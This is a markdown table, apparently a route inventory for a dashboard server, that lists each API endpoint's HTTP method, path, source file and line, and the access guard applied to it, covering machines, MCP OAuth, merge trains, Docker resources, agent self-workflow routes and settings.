| POST | `/api/issues/:id/generate-tasks` | `src/dashboard/server/routes/issues.ts:651` | none |
| GET | `/api/issues/:id/pr` | `src/dashboard/server/routes/issues.ts:665` | none |
| GET | `/api/issues/:id/pr/diff` | `src/dashboard/server/routes/issues.ts:679` | none |
| GET | `/api/issues/:id/pr/details` | `src/dashboard/server/routes/issues.ts:693` | none |
| GET | `/api/issues/:id/check-runs` | `src/dashboard/server/routes/issues.ts:707` | none |
| GET | `/api/issues/:id/discussions` | `src/dashboard/server/routes/issues.ts:721` | none |
| GET | `/api/issues/:id/costs` | `src/dashboard/server/routes/issues.ts:762` | none |
| GET | `/api/issues/resource-allocated` | `src/dashboard/server/routes/issues.ts:835` | none |
| GET | `/api/issues/:id/resource-details` | `src/dashboard/server/routes/issues.ts:845` | none |
| GET | `/api/jev/settings` | `src/dashboard/server/routes/jev.ts:30` | none |
| PUT | `/api/jev/settings` | `src/dashboard/server/routes/jev.ts:36` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/jev/usage` | `src/dashboard/server/routes/jev.ts:58` | none |
| POST | `/api/joins` | `src/dashboard/server/routes/joins.ts:203` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/joins/:code` | `src/dashboard/server/routes/joins.ts:215` | rejectUnauthorizedDashboardRequest |
| GET | `/api/joins/:code/events` | `src/dashboard/server/routes/joins.ts:226` | rejectUnauthorizedDashboardRequest |
| POST | `/api/joins/:code/signal` | `src/dashboard/server/routes/joins.ts:243` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/joins/:code/ice-servers` | `src/dashboard/server/routes/joins.ts:256` | rejectUnsafeDashboardMutationRequest |
| DELETE | `/api/joins/:code` | `src/dashboard/server/routes/joins.ts:268` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/share-probe` | `src/dashboard/server/routes/joins.ts:279` | delegate(request) |
| OPTIONS | `/api/share-probe` | `src/dashboard/server/routes/joins.ts:292` | delegate(request) |
| GET | `/api/knowledge-viewer/status` | `src/dashboard/server/routes/knowledge-viewer.ts:222` | rejectUnauthorizedDashboardRequest |
| POST | `/api/knowledge-viewer/install` | `src/dashboard/server/routes/knowledge-viewer.ts:236` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/knowledge-viewer/start` | `src/dashboard/server/routes/knowledge-viewer.ts:254` | rejectUnsafeDashboardMutationRequest |
| GET | `/knowledge-viewer/*` | `src/dashboard/server/routes/knowledge-viewer.ts:272` | rejectUnauthorizedDashboardRequest |
| POST | `/api/lanes` | `src/dashboard/server/routes/lanes.ts:253` | validateOrigin |
| GET | `/api/lanes` | `src/dashboard/server/routes/lanes.ts:277` | validateOrigin |
| GET | `/api/lanes/:name` | `src/dashboard/server/routes/lanes.ts:296` | validateOrigin |
| POST | `/api/lanes/:name/reap` | `src/dashboard/server/routes/lanes.ts:325` | validateOrigin |
| POST | `/api/lanes/:name/stop` | `src/dashboard/server/routes/lanes.ts:366` | validateOrigin |
| GET | `/api/linear-mcp-auth` | `src/dashboard/server/routes/linear-mcp-auth.ts:110` | none |
| POST | `/api/linear-mcp-auth/callback` | `src/dashboard/server/routes/linear-mcp-auth.ts:119` | rejectInvalidOrigin |
| POST | `/api/linear-mcp-auth/complete` | `src/dashboard/server/routes/linear-mcp-auth.ts:151` | rejectInvalidOrigin |
| POST | `/api/linear-mcp-auth/connect` | `src/dashboard/server/routes/linear-mcp-auth.ts:170` | rejectInvalidOrigin |
| POST | `/api/linear-mcp-auth/verify` | `src/dashboard/server/routes/linear-mcp-auth.ts:197` | rejectInvalidOrigin |
| POST | `/api/linked-conversations/open-in-editor` | `src/dashboard/server/routes/linked-open.ts:60` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/machines/versions` | `src/dashboard/server/routes/machines-fleet.ts:273` | rejectUnauthorizedDashboardRequest |
| POST | `/api/machines/update` | `src/dashboard/server/routes/machines-fleet.ts:284` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/machines/fly` | `src/dashboard/server/routes/machines-fly.ts:65` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/machines/fly/enable-remote` | `src/dashboard/server/routes/machines-fly.ts:100` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/machines/exchange` | `src/dashboard/server/routes/machines-peer.ts:118` | delegate(request) |
| POST | `/api/machines/approval-exchange` | `src/dashboard/server/routes/machines-peer.ts:134` | delegate(request) |
| GET | `/api/machines/heartbeat` | `src/dashboard/server/routes/machines-peer.ts:156` | delegate(request) |
| GET | `/api/machines/conversations` | `src/dashboard/server/routes/machines-peer.ts:221` | delegate(request) |
| GET | `/api/machines/projects` | `src/dashboard/server/routes/machines-peer.ts:250` | delegate(request) |
| GET | `/api/machines/needs-you` | `src/dashboard/server/routes/machines-peer.ts:279` | delegate(request) |
| GET | `/api/machines/issue-activity` | `src/dashboard/server/routes/machines-peer.ts:299` | delegate(request) |
| GET | `/api/machines/projects/:key/source` | `src/dashboard/server/routes/machines-projects.ts:85` | delegate(request) |
| GET | `/api/machines/projects/:key/file` | `src/dashboard/server/routes/machines-projects.ts:95` | delegate(request) |
| POST | `/api/machines/ssh` | `src/dashboard/server/routes/machines-ssh.ts:102` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/machines/ssh/test` | `src/dashboard/server/routes/machines-ssh.ts:125` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/machines/ssh/config-hosts` | `src/dashboard/server/routes/machines-ssh.ts:139` | rejectUnauthorizedDashboardRequest |
| POST | `/api/machines/work/lanes` | `src/dashboard/server/routes/machines-work-lanes.ts:250` | delegate(request) |
| GET | `/api/machines/work/lanes/:name/status` | `src/dashboard/server/routes/machines-work-lanes.ts:262` | delegate(request) |
| POST | `/api/machines/work/lanes/:name/reap` | `src/dashboard/server/routes/machines-work-lanes.ts:275` | delegate(request) |
| POST | `/api/machines/work/conversations` | `src/dashboard/server/routes/machines-work.ts:302` | delegate(request) |
| POST | `/api/machines/work/workers` | `src/dashboard/server/routes/machines-work.ts:312` | delegate(request) |
| POST | `/api/machines/work/issues/:id/start` | `src/dashboard/server/routes/machines-work.ts:322` | delegate(request) |
| POST | `/api/machines/work/projects` | `src/dashboard/server/routes/machines-work.ts:333` | delegate(request) |
| GET | `/api/machines/work/projects/:jobId` | `src/dashboard/server/routes/machines-work.ts:343` | delegate(request) |
| POST | `/api/machines/link` | `src/dashboard/server/routes/machines.ts:247` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/machines` | `src/dashboard/server/routes/machines.ts:289` | rejectUnauthorizedDashboardRequest |
| DELETE | `/api/machines/self` | `src/dashboard/server/routes/machines.ts:300` | delegate(request) |
| DELETE | `/api/machines/:id` | `src/dashboard/server/routes/machines.ts:309` | rejectUnauthorizedDashboardRequest |
| POST | `/api/machines/:id/reconnect` | `src/dashboard/server/routes/machines.ts:324` | rejectUnauthorizedDashboardRequest |
| POST | `/api/machines/:id/routes` | `src/dashboard/server/routes/machines.ts:377` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/machines/:id/forwards` | `src/dashboard/server/routes/machines.ts:435` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/machines/forwards` | `src/dashboard/server/routes/machines.ts:448` | rejectUnauthorizedDashboardRequest |
| DELETE | `/api/machines/forwards/:forwardId` | `src/dashboard/server/routes/machines.ts:459` | rejectUnauthorizedDashboardRequest |
| PUT | `/api/machines/sharing` | `src/dashboard/server/routes/machines.ts:471` | rejectUnsafeDashboardMutationRequest |
| PATCH | `/api/machines/:id` | `src/dashboard/server/routes/machines.ts:498` | rejectUnsafeDashboardMutationRequest |
| DELETE | `/api/machines/inbound/:tokenId` | `src/dashboard/server/routes/machines.ts:511` | rejectUnauthorizedDashboardRequest |
| GET | `/api/mcp-oauth/approvals` | `src/dashboard/server/routes/mcp-oauth-admin.ts:56` | delegate(request) |
| POST | `/api/mcp-oauth/approvals/:id` | `src/dashboard/server/routes/mcp-oauth-admin.ts:63` | delegate(request) |
| GET | `/api/mcp-oauth/sign-ins` | `src/dashboard/server/routes/mcp-oauth-admin.ts:74` | delegate(request) |
| DELETE | `/api/mcp-oauth/sign-ins/:familyId` | `src/dashboard/server/routes/mcp-oauth-admin.ts:81` | delegate(request) |
| POST | `/api/mcp-oauth/issue` | `src/dashboard/server/routes/mcp-oauth-admin.ts:90` | delegate(request) |
| POST | `/oauth/mcp/register` | `src/dashboard/server/routes/mcp-oauth.ts:116` | delegate(request) |
| GET | `/oauth/mcp/authorize` | `src/dashboard/server/routes/mcp-oauth.ts:145` | delegate(request) |
| GET | `/oauth/mcp/authorize/status` | `src/dashboard/server/routes/mcp-oauth.ts:159` | delegate(request) |
| POST | `/oauth/mcp/token` | `src/dashboard/server/routes/mcp-oauth.ts:164` | delegate(request) |
| POST | `/oauth/mcp/revoke` | `src/dashboard/server/routes/mcp-oauth.ts:179` | delegate(request) |
| GET | `/.well-known/oauth-protected-resource` | `src/dashboard/server/routes/mcp-oauth.ts:190` | none |
| GET | `/.well-known/oauth-protected-resource/mcp` | `src/dashboard/server/routes/mcp-oauth.ts:191` | none |
| GET | `/.well-known/oauth-authorization-server` | `src/dashboard/server/routes/mcp-oauth.ts:192` | none |
| GET | `/api/mcp/public` | `src/dashboard/server/routes/mcp-public.ts:61` | delegate(request) |
| PUT | `/api/mcp/public` | `src/dashboard/server/routes/mcp-public.ts:68` | delegate(request) |
| POST | `/mcp` | `src/dashboard/server/routes/mcp.ts:98` | validateOriginHeaders |
| GET | `/mcp` | `src/dashboard/server/routes/mcp.ts:140` | none |
| DELETE | `/mcp` | `src/dashboard/server/routes/mcp.ts:141` | none |
| POST | `/api/merge-train/strikes/:issueId/merge` | `src/dashboard/server/routes/merge-train-lanes.ts:22` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/merge-train/board` | `src/dashboard/server/routes/merge-train-lanes.ts:37` | delegate(request) |
| POST | `/api/merge-train/policy/:issueId` | `src/dashboard/server/routes/merge-train-lanes.ts:54` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/merge-train/queues` | `src/dashboard/server/routes/merge-train.ts:384` | none |
| GET | `/api/merge-train/generations` | `src/dashboard/server/routes/merge-train.ts:392` | none |
| POST | `/api/merge-train/generations/:name/stack` | `src/dashboard/server/routes/merge-train.ts:400` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/merge-train/generations/:name/promote` | `src/dashboard/server/routes/merge-train.ts:416` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/merge-train/generations/:name/ship` | `src/dashboard/server/routes/merge-train.ts:460` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/merge-train/assemble` | `src/dashboard/server/routes/merge-train.ts:484` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/merge-train/merge-next` | `src/dashboard/server/routes/merge-train.ts:503` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/merge-train/auto-merge` | `src/dashboard/server/routes/merge-train.ts:809` | none |
| GET | `/api/merge-train/merge-backend` | `src/dashboard/server/routes/merge-train.ts:818` | none |
| GET | `/api/merge-train/config` | `src/dashboard/server/routes/merge-train.ts:827` | none |
| POST | `/api/merge-train/config` | `src/dashboard/server/routes/merge-train.ts:835` | requireTrustedOrigin |
| GET | `/api/merge-train/auto-merge/pending` | `src/dashboard/server/routes/merge-train.ts:849` | none |
| GET | `/api/merge-train/auto-merge/problems` | `src/dashboard/server/routes/merge-train.ts:857` | none |
| POST | `/api/merge-train/auto-merge/schedule` | `src/dashboard/server/routes/merge-train.ts:865` | requireTrustedOrigin |
| DELETE | `/api/merge-train/auto-merge/:id` | `src/dashboard/server/routes/merge-train.ts:879` | requireTrustedOrigin |
| GET | `/api/merge-train/merge-blockers` | `src/dashboard/server/routes/merge-train.ts:892` | none |
| GET | `/api/metrics/summary` | `src/dashboard/server/routes/metrics.ts:153` | none |
| GET | `/api/metrics/costs` | `src/dashboard/server/routes/metrics.ts:178` | none |
| GET | `/api/metrics/stuck` | `src/dashboard/server/routes/metrics.ts:196` | none |
| GET | `/api/activity` | `src/dashboard/server/routes/metrics.ts:215` | none |
| GET | `/api/activity/detailed` | `src/dashboard/server/routes/metrics.ts:228` | none |
| GET | `/api/activity/tts` | `src/dashboard/server/routes/metrics.ts:249` | none |
| GET | `/api/activity/:id` | `src/dashboard/server/routes/metrics.ts:267` | none |
| GET | `/api/git-activity` | `src/dashboard/server/routes/metrics.ts:330` | delegate(request) |
| GET | `/api/deacon/status` | `src/dashboard/server/routes/misc/deacon.ts:23` | none |
| GET | `/api/deacon/logs` | `src/dashboard/server/routes/misc/deacon.ts:43` | delegate(request) |
| POST | `/api/deacon/patrol` | `src/dashboard/server/routes/misc/deacon.ts:70` | none |
| GET | `/api/deacon/pause` | `src/dashboard/server/routes/misc/deacon.ts:96` | none |
| POST | `/api/deacon/pause` | `src/dashboard/server/routes/misc/deacon.ts:114` | none |
| GET | `/api/effort/default` | `src/dashboard/server/routes/misc/effort-default.ts:20` | delegate(request) |
| GET | `/api/system/health` | `src/dashboard/server/routes/misc/health.ts:115` | none |
| GET | `/api/godview/system-health` | `src/dashboard/server/routes/misc/health.ts:123` | none |
| GET | `/api/deploy/staleness` | `src/dashboard/server/routes/misc/health.ts:131` | none |
| GET | `/api/health/agents` | `src/dashboard/server/routes/misc/health.ts:323` | none |
| POST | `/api/health/agents/:id/ping` | `src/dashboard/server/routes/misc/health.ts:340` | delegate(request) |
| GET | `/api/version` | `src/dashboard/server/routes/misc/meta.ts:60` | none |
| GET | `/api/prerequisites` | `src/dashboard/server/routes/misc/meta.ts:82` | delegate(request) |
| GET | `/api/diagnostics/setup` | `src/dashboard/server/routes/misc/meta.ts:94` | none |
| GET | `/api/sync-status` | `src/dashboard/server/routes/misc/meta.ts:105` | none |
| POST | `/api/system/sync` | `src/dashboard/server/routes/misc/meta.ts:111` | none |
| GET | `/api/registered-projects` | `src/dashboard/server/routes/misc/meta.ts:124` | none |
| GET | `/api/confirmations` | `src/dashboard/server/routes/misc/meta.ts:156` | none |
| POST | `/api/confirmations/:id/respond` | `src/dashboard/server/routes/misc/meta.ts:164` | delegate(request) |
| GET | `/api/skills` | `src/dashboard/server/routes/misc/meta.ts:204` | none |
| GET | `/api/cache-status` | `src/dashboard/server/routes/misc/meta.ts:258` | none |
| POST | `/api/cache/clear` | `src/dashboard/server/routes/misc/meta.ts:273` | none |
| GET | `/api/metrics/runtimes` | `src/dashboard/server/routes/misc/meta.ts:289` | none |
| GET | `/api/metrics/tasks` | `src/dashboard/server/routes/misc/meta.ts:340` | delegate(request) |
| POST | `/api/dev/rebuild` | `src/dashboard/server/routes/misc/meta.ts:388` | none |
| POST | `/api/system/restart-dashboard` | `src/dashboard/server/routes/misc/meta.ts:416` | none |
| GET | `/api/planning/:issueId/status` | `src/dashboard/server/routes/misc/planning.ts:81` | delegate(request) |
| POST | `/api/planning/:issueId/message` | `src/dashboard/server/routes/misc/planning.ts:169` | delegate(request) |
| DELETE | `/api/planning/:issueId` | `src/dashboard/server/routes/misc/planning.ts:446` | delegate(request) |
| GET | `/api/project-mappings` | `src/dashboard/server/routes/misc/project-mappings.ts:15` | none |
| PUT | `/api/project-mappings` | `src/dashboard/server/routes/misc/project-mappings.ts:23` | none |
| POST | `/api/project-mappings` | `src/dashboard/server/routes/misc/project-mappings.ts:39` | none |
| GET | `/api/skills/overrides` | `src/dashboard/server/routes/misc/skill-overrides.ts:63` | delegate(request) |
| PUT | `/api/skills/overrides` | `src/dashboard/server/routes/misc/skill-overrides.ts:95` | none |
| GET | `/api/skills/packs/available` | `src/dashboard/server/routes/misc/skill-packs.ts:81` | none |
| POST | `/api/skills/packs/preview` | `src/dashboard/server/routes/misc/skill-packs.ts:93` | none |
| POST | `/api/skills/packs` | `src/dashboard/server/routes/misc/skill-packs.ts:109` | none |
| POST | `/api/trackers/refresh` | `src/dashboard/server/routes/misc/trackers.ts:23` | none |
| GET | `/api/tracker-status` | `src/dashboard/server/routes/misc/trackers.ts:43` | none |
| POST | `/api/rally/validate` | `src/dashboard/server/routes/misc/trackers.ts:131` | none |
| GET | `/api/update/status` | `src/dashboard/server/routes/misc/updates.ts:39` | none |
| POST | `/api/update/check` | `src/dashboard/server/routes/misc/updates.ts:45` | none |
| POST | `/api/update/install` | `src/dashboard/server/routes/misc/updates.ts:51` | none |
| GET | `/api/model-presets` | `src/dashboard/server/routes/model-presets.ts:60` | none |
| GET | `/api/model-presets/:id/plan` | `src/dashboard/server/routes/model-presets.ts:66` | none |
| POST | `/api/model-presets/:id/apply` | `src/dashboard/server/routes/model-presets.ts:82` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/model-presets/undo` | `src/dashboard/server/routes/model-presets.ts:109` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/needs-you` | `src/dashboard/server/routes/needs-you.ts:108` | none |
| GET | `/api/orders/backlog-candidates` | `src/dashboard/server/routes/orders.ts:596` | delegate(request) |
| GET | `/api/orders` | `src/dashboard/server/routes/orders.ts:611` | delegate(request) |
| POST | `/api/orders` | `src/dashboard/server/routes/orders.ts:620` | delegate(request) |
| GET | `/api/orders/:id` | `src/dashboard/server/routes/orders.ts:633` | delegate(request) |
| PATCH | `/api/orders/:id` | `src/dashboard/server/routes/orders.ts:643` | delegate(request) |
| POST | `/api/orders/:id/items` | `src/dashboard/server/routes/orders.ts:657` | delegate(request) |
| DELETE | `/api/orders/:id/items/:issue` | `src/dashboard/server/routes/orders.ts:671` | delegate(request) |
| PATCH | `/api/orders/:id/items/:issue` | `src/dashboard/server/routes/orders.ts:688` | delegate(request) |
| POST | `/api/orders/:id/start` | `src/dashboard/server/routes/orders.ts:708` | delegate(request) |
| GET | `/api/orders/:id/preview-brief` | `src/dashboard/server/routes/orders.ts:720` | delegate(request) |
| POST | `/api/pairing/credentials` | `src/dashboard/server/routes/pairing.ts:72` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/pairing/exchange` | `src/dashboard/server/routes/pairing.ts:102` | validateOrigin |
| GET | `/api/devices` | `src/dashboard/server/routes/pairing.ts:173` | rejectUnauthorizedDashboardRequest |
| DELETE | `/api/devices/:id` | `src/dashboard/server/routes/pairing.ts:185` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/palette/commands` | `src/dashboard/server/routes/palette.ts:449` | none |
| GET | `/api/palette/search` | `src/dashboard/server/routes/palette.ts:505` | validateOrigin |
| GET | `/api/parked` | `src/dashboard/server/routes/parked.ts:147` | none |
| POST | `/api/phones/exchange` | `src/dashboard/server/routes/phones.ts:136` | delegate(request) |
| DELETE | `/api/phones/self` | `src/dashboard/server/routes/phones.ts:165` | delegate(request) |
| PUT | `/api/phones/self/push-key` | `src/dashboard/server/routes/phones.ts:196` | rejectUnsafeDashboardMutationRequest |
| PUT | `/api/phones/self/notification-preferences` | `src/dashboard/server/routes/phones.ts:228` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/pipeline/membership` | `src/dashboard/server/routes/pipeline-membership.ts:45` | delegate(request) |
| POST | `/api/pipeline/membership/refresh` | `src/dashboard/server/routes/pipeline-membership.ts:99` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/projects/:projectKey/changes` | `src/dashboard/server/routes/project-changes.ts:14` | delegate(request) |
| GET | `/api/projects/suggestions` | `src/dashboard/server/routes/project-create-routes.ts:75` | rejectUnauthorizedDashboardRequest |
| GET | `/api/projects/create-jobs/:jobId` | `src/dashboard/server/routes/project-create-routes.ts:97` | rejectUnauthorizedDashboardRequest |
| POST | `/api/projects/create-jobs/:jobId/cancel` | `src/dashboard/server/routes/project-create-routes.ts:126` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/projects/create-jobs/reconcile` | `src/dashboard/server/routes/project-create-routes.ts:162` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/projects/:projectKey/finish-setup` | `src/dashboard/server/routes/project-create-routes.ts:223` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/projects` | `src/dashboard/server/routes/project-create-routes.ts:267` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/projects/:projectKey/rename` | `src/dashboard/server/routes/project-rename.ts:17` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/projects/:projectKey/merge-train` | `src/dashboard/server/routes/projects-merge-train.ts:14` | none |
| POST | `/api/projects/:projectKey/merge-train` | `src/dashboard/server/routes/projects-merge-train.ts:32` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/projects/:projectKey/session-tree` | `src/dashboard/server/routes/projects.ts:485` | none |
| GET | `/api/session-trees` | `src/dashboard/server/routes/projects.ts:636` | delegate(request) |
| GET | `/api/projects/:projectKey/release-status` | `src/dashboard/server/routes/projects.ts:689` | none |
| GET | `/api/projects/:projectKey/version-sync` | `src/dashboard/server/routes/projects.ts:766` | rejectUnauthorizedDashboardRequest |
| PUT | `/api/projects/:projectKey/version-sync` | `src/dashboard/server/routes/projects.ts:779` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/projects/:projectKey/auto-merge-default` | `src/dashboard/server/routes/projects.ts:794` | none |
| POST | `/api/projects/:projectKey/auto-merge-default` | `src/dashboard/server/routes/projects.ts:807` | none |
| GET | `/api/projects/:projectKey/swarm-policy` | `src/dashboard/server/routes/projects.ts:824` | none |
| POST | `/api/projects/:projectKey/swarm-policy` | `src/dashboard/server/routes/projects.ts:830` | none |
| GET | `/api/issues/:issueId/swarm-policy` | `src/dashboard/server/routes/projects.ts:842` | none |
| GET | `/api/issues/:issueId/staffing` | `src/dashboard/server/routes/projects.ts:880` | none |
| POST | `/api/projects/resolve` | `src/dashboard/server/routes/projects.ts:896` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/push/vapid-public-key` | `src/dashboard/server/routes/push.ts:53` | rejectUnauthorizedDashboardRequest |
| GET | `/api/push/status` | `src/dashboard/server/routes/push.ts:65` | rejectUnauthorizedDashboardRequest |
| POST | `/api/push/subscriptions` | `src/dashboard/server/routes/push.ts:76` | rejectUnsafeDashboardMutationRequest |
| DELETE | `/api/push/subscriptions/:id` | `src/dashboard/server/routes/push.ts:103` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/push/test` | `src/dashboard/server/routes/push.ts:116` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/push/history` | `src/dashboard/server/routes/push.ts:128` | rejectUnauthorizedDashboardRequest |
| POST | `/api/remote/work-agents` | `src/dashboard/server/routes/remote-work-agents.ts:68` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/remote/status` | `src/dashboard/server/routes/remote.ts:85` | none |
| GET | `/api/remote/workspaces` | `src/dashboard/server/routes/remote.ts:126` | none |
| GET | `/api/remote/workspaces/:issueId` | `src/dashboard/server/routes/remote.ts:151` | none |
| POST | `/api/remote/workspaces/:issueId/start` | `src/dashboard/server/routes/remote.ts:188` | none |
| POST | `/api/remote/workspaces/:issueId/stop` | `src/dashboard/server/routes/remote.ts:219` | none |
| POST | `/api/remote/workspaces/:issueId/agent/start` | `src/dashboard/server/routes/remote.ts:250` | none |
| POST | `/api/remote/workspaces/:issueId/agent/stop` | `src/dashboard/server/routes/remote.ts:288` | none |
| GET | `/api/remote/workspaces/:issueId/agent/output` | `src/dashboard/server/routes/remote.ts:314` | delegate(request) |
| POST | `/api/remote/workspaces/:issueId/agent/tell` | `src/dashboard/server/routes/remote.ts:342` | none |
| GET | `/api/resources/:containerId/history` | `src/dashboard/server/routes/resources/containers.ts:31` | none |
| GET | `/api/resources/:containerId/details` | `src/dashboard/server/routes/resources/containers.ts:46` | none |
| DELETE | `/api/resources/docker/container/:id` | `src/dashboard/server/routes/resources/containers.ts:111` | none |
| POST | `/api/resources/docker/container/:id/restart` | `src/dashboard/server/routes/resources/containers.ts:132` | none |
| POST | `/api/resources/docker/container/:id/start` | `src/dashboard/server/routes/resources/containers.ts:153` | none |
| GET | `/api/resources/docker/container/:id/logs` | `src/dashboard/server/routes/resources/containers.ts:174` | none |
| POST | `/api/resources/docker/container/:id/stop` | `src/dashboard/server/routes/resources/containers.ts:240` | none |
| POST | `/api/resources/docker/container/:id/pause` | `src/dashboard/server/routes/resources/containers.ts:249` | none |
| POST | `/api/resources/docker/container/:id/unpause` | `src/dashboard/server/routes/resources/containers.ts:258` | none |
| GET | `/api/resources/history/24h` | `src/dashboard/server/routes/resources/history.ts:172` | none |
| POST | `/api/resources/docker/prune-containers` | `src/dashboard/server/routes/resources/prune.ts:14` | none |
| DELETE | `/api/resources/docker/network/:name` | `src/dashboard/server/routes/resources/prune.ts:28` | none |
| DELETE | `/api/resources/docker/volume/:name` | `src/dashboard/server/routes/resources/prune.ts:49` | none |
| POST | `/api/resources/docker/prune-volumes` | `src/dashboard/server/routes/resources/prune.ts:70` | none |
| DELETE | `/api/resources/venvs/:issue` | `src/dashboard/server/routes/resources/reclaim.ts:135` | none |
| GET | `/api/resources` | `src/dashboard/server/routes/resources/snapshot.ts:174` | none |
| POST | `/api/resources/stacks/:issueId/start` | `src/dashboard/server/routes/resources/stack-verbs.ts:36` | none |
| POST | `/api/resources/stacks/:issueId/stop` | `src/dashboard/server/routes/resources/stack-verbs.ts:45` | none |
| POST | `/api/resources/stacks/:issueId/pause` | `src/dashboard/server/routes/resources/stack-verbs.ts:54` | none |
| GET | `/api/resources/stacks/:issueId/teardown-estimate` | `src/dashboard/server/routes/resources/teardown.ts:63` | none |
| POST | `/api/resources/stacks/:issueId/teardown` | `src/dashboard/server/routes/resources/teardown.ts:72` | none |
| POST | `/api/restart-gate/requests` | `src/dashboard/server/routes/restart-gate.ts:44` | none |
| POST | `/api/restart-gate/claim` | `src/dashboard/server/routes/restart-gate.ts:78` | none |
| POST | `/api/restart-gate/withdraw` | `src/dashboard/server/routes/restart-gate.ts:94` | none |
| POST | `/api/restart-gate/approve` | `src/dashboard/server/routes/restart-gate.ts:110` | none |
| GET | `/api/restart-gate` | `src/dashboard/server/routes/restart-gate.ts:133` | none |
| GET | `/api/self/jobs/:id` | `src/dashboard/server/routes/self-jobs.ts:72` | delegate(request) |
| GET | `/api/self/jobs/:id/wait` | `src/dashboard/server/routes/self-jobs.ts:83` | delegate(request) |
| POST | `/api/self/lanes` | `src/dashboard/server/routes/self-lanes.ts:209` | validateOrigin |
| POST | `/api/self/lanes/wait` | `src/dashboard/server/routes/self-lanes.ts:225` | validateOrigin |
| POST | `/api/self/lanes/report` | `src/dashboard/server/routes/self-lanes.ts:240` | validateOrigin |
| POST | `/api/self/memory/facts` | `src/dashboard/server/routes/self-memory.ts:200` | delegate(request) |
| POST | `/api/self/memory/search` | `src/dashboard/server/routes/self-memory.ts:212` | delegate(request) |
| POST | `/api/self/pull-request-watches` | `src/dashboard/server/routes/self-pull-requests.ts:172` | delegate(request) |
| GET | `/api/self/pull-request-watches` | `src/dashboard/server/routes/self-pull-requests.ts:183` | delegate(request) |
| DELETE | `/api/self/pull-request-watches/:id` | `src/dashboard/server/routes/self-pull-requests.ts:193` | delegate(request) |
| POST | `/api/self/pull-requests` | `src/dashboard/server/routes/self-pull-requests.ts:205` | delegate(request) |
| POST | `/api/self/secret-requests` | `src/dashboard/server/routes/self-requests.ts:225` | delegate(request) |
| GET | `/api/self/secret-requests/:id/wait` | `src/dashboard/server/routes/self-requests.ts:236` | delegate(request) |
| POST | `/api/self/machine-link-requests` | `src/dashboard/server/routes/self-requests.ts:250` | delegate(request) |
| GET | `/api/self/machine-link-requests/:id/wait` | `src/dashboard/server/routes/self-requests.ts:261` | delegate(request) |
| POST | `/api/self/workers` | `src/dashboard/server/routes/self-workers.ts:243` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/self/workers/:id/wait` | `src/dashboard/server/routes/self-workers.ts:257` | delegate(request) |
| GET | `/api/self/workers` | `src/dashboard/server/routes/self-workers.ts:272` | delegate(request) |
| GET | `/api/self/workers/:id` | `src/dashboard/server/routes/self-workers.ts:283` | delegate(request) |
| POST | `/api/self/tasks/claim` | `src/dashboard/server/routes/self-workflow.ts:250` | delegate(request) |
| POST | `/api/self/tasks/done` | `src/dashboard/server/routes/self-workflow.ts:262` | delegate(request) |
| POST | `/api/self/tasks/block` | `src/dashboard/server/routes/self-workflow.ts:274` | delegate(request) |
| POST | `/api/self/done` | `src/dashboard/server/routes/self-workflow.ts:286` | delegate(request) |
| POST | `/api/self/handoff` | `src/dashboard/server/routes/self-workflow.ts:298` | delegate(request) |
| POST | `/api/self/worker-report` | `src/dashboard/server/routes/self-workflow.ts:310` | delegate(request) |
| GET | `/api/semgrep/settings` | `src/dashboard/server/routes/semgrep.ts:49` | none |
| PUT | `/api/semgrep/settings` | `src/dashboard/server/routes/semgrep.ts:64` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/projects/:projectKey/sast` | `src/dashboard/server/routes/semgrep.ts:86` | none |
| POST | `/api/projects/:projectKey/sast` | `src/dashboard/server/routes/semgrep.ts:100` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/conversations/:name/send-now` | `src/dashboard/server/routes/send-now.ts:19` | validateOrigin |
| POST | `/api/agents/:id/send-now` | `src/dashboard/server/routes/send-now.ts:32` | validateOrigin |
| GET | `/api/settings/resolved` | `src/dashboard/server/routes/settings-resolved.ts:13` | rejectUnauthorizedDashboardRequest |
| GET | `/api/settings` | `src/dashboard/server/routes/settings.ts:124` | none |
| GET | `/api/settings/available-models` | `src/dashboard/server/routes/settings.ts:135` | none |
| GET | `/api/settings/optimal-defaults` | `src/dashboard/server/routes/settings.ts:146` | none |
| GET | `/api/settings/minimax-defaults` | `src/dashboard/server/routes/settings.ts:157` | none |
| GET | `/api/settings/claude-auth` | `src/dashboard/server/routes/settings.ts:168` | none |
| GET | `/api/settings/openai-auth` | `src/dashboard/server/routes/settings.ts:179` | none |
| POST | `/api/settings/test-api-key` | `src/dashboard/server/routes/settings.ts:193` | delegate(request) |
